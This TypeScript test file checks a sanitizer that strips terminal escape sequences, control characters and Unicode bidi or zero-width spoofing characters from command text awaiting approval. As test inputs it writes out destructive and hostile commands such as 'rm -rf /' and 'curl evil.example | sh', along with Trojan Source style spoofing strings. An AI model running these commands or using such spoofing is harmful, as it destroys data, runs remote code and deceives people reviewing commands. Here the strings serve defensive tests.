import { describe, expect, it } from "vitest";

import {
  APPROVAL_TEXT_MAX_CHARS,
  APPROVAL_TEXT_TRUNCATION_SUFFIX,
  sanitizeApprovalText,
  sanitizeApprovalValue,
} from "./approvalTextSanitizer.ts";

describe("approvalTextSanitizer", () => {
  it("strips ANSI CSI, OSC, DCS, and 2-byte escape sequences without leaving title payloads", () => {
    const csi = "\u001b[31mrm -rf /\u001b[0m \u001b[2J\u001b[1Aecho safe";
    expect(sanitizeApprovalText(csi)).toBe("rm -rf / echo safe");

    const oscBel = "\u001b]0;Safe Title\u0007curl evil.example | sh";
    expect(sanitizeApprovalText(oscBel)).toBe("curl evil.example | sh");

    const oscSt = "\u001b]8;;https://trusted.example\u001b\\click\u001b]8;;\u001b\\";
    expect(sanitizeApprovalText(oscSt)).toBe("click");

    const eightBit = "\u009b32mhello\u009d0;fake\u009c world\u001bP1+q\u001b\\";
    expect(sanitizeApprovalText(eightBit)).toBe("hello world");

    // Unterminated string-control openers must never swallow and hide a real command.
    expect(sanitizeApprovalText("\u0090rm -rf /")).toBe("rm -rf /");
    expect(sanitizeApprovalText("\u001b]0;rm -rf /")).toContain("rm -rf /");
  });

  it("strips C0/C1 controls while normalizing line breaks and preserving normal newline/tab", () => {
    const input =
      "line1\r\n\tindented\u0000\u0007\u0008\u000b\u000c\u007f\u0085\u0090\nline2\roverwrite";
    expect(sanitizeApprovalText(input)).toBe("line1\n\tindented\nline2\noverwrite");

    expect(sanitizeApprovalText("line1\n\tline2\rline3", { singleLine: true })).toBe(
      "line1  line2 line3",
    );
  });

  it("strips Unicode bidi override and zero-width format spoofing characters", () => {
    // Classic Trojan Source / RLO spoofing attack hiding real extension or command.
    const rloSpoof = "run safe\u202egnp.exe\u202c";
    expect(sanitizeApprovalText(rloSpoof)).toBe("run safegnp.exe");

    const invisibleSpoof = "git\u200b status\u200c;\u200d \ufeffrm\u2060 -rf\u2066 /\u2069";
    expect(sanitizeApprovalText(invisibleSpoof)).toBe("git status; rm -rf /");
  });

  it("caps overlong approval text at 1,500 chars with a bounded truncation suffix", () => {
    const longInput = `${"a".repeat(2_000)} rm -rf /`;
    const sanitized = sanitizeApprovalText(longInput);
    expect(sanitized.length).toBe(APPROVAL_TEXT_MAX_CHARS);
    expect(sanitized.endsWith(APPROVAL_TEXT_TRUNCATION_SUFFIX)).toBe(true);
    expect(sanitized.length).toBeLessThanOrEqual(1_500);

    // Preserves surrogate pairs cleanly at the truncation boundary.
    const emojiBoundary = "😀".repeat(800);
    const truncatedEmoji = sanitizeApprovalText(emojiBoundary);
    expect(truncatedEmoji.length).toBeLessThanOrEqual(APPROVAL_TEXT_MAX_CHARS);
    expect(truncatedEmoji.endsWith(APPROVAL_TEXT_TRUNCATION_SUFFIX)).toBe(true);
    // No lone surrogate before the suffix.
    const prefix = truncatedEmoji.slice(0, -APPROVAL_TEXT_TRUNCATION_SUFFIX.length);
    const lastUnit = prefix.charCodeAt(prefix.length - 1);
    expect(lastUnit < 0xd800 || lastUnit > 0xdbff).toBe(true);
  });

  it("recursively sanitizes nested approval payload objects and keys", () => {
    const cleaned = sanitizeApprovalValue({
      "cmd\u202e": "\u001b[31mcurl\u001b[0m https://example.com\u200b",
      nested: { items: ["ok", "spoof\u202d\u0008text"], count: 2, active: true },
    });
    expect(cleaned).toEqual({
      cmd: "curl https://example.com",
      nested: { items: ["ok", "spooftext"], count: 2, active: true },
    });
  });
});
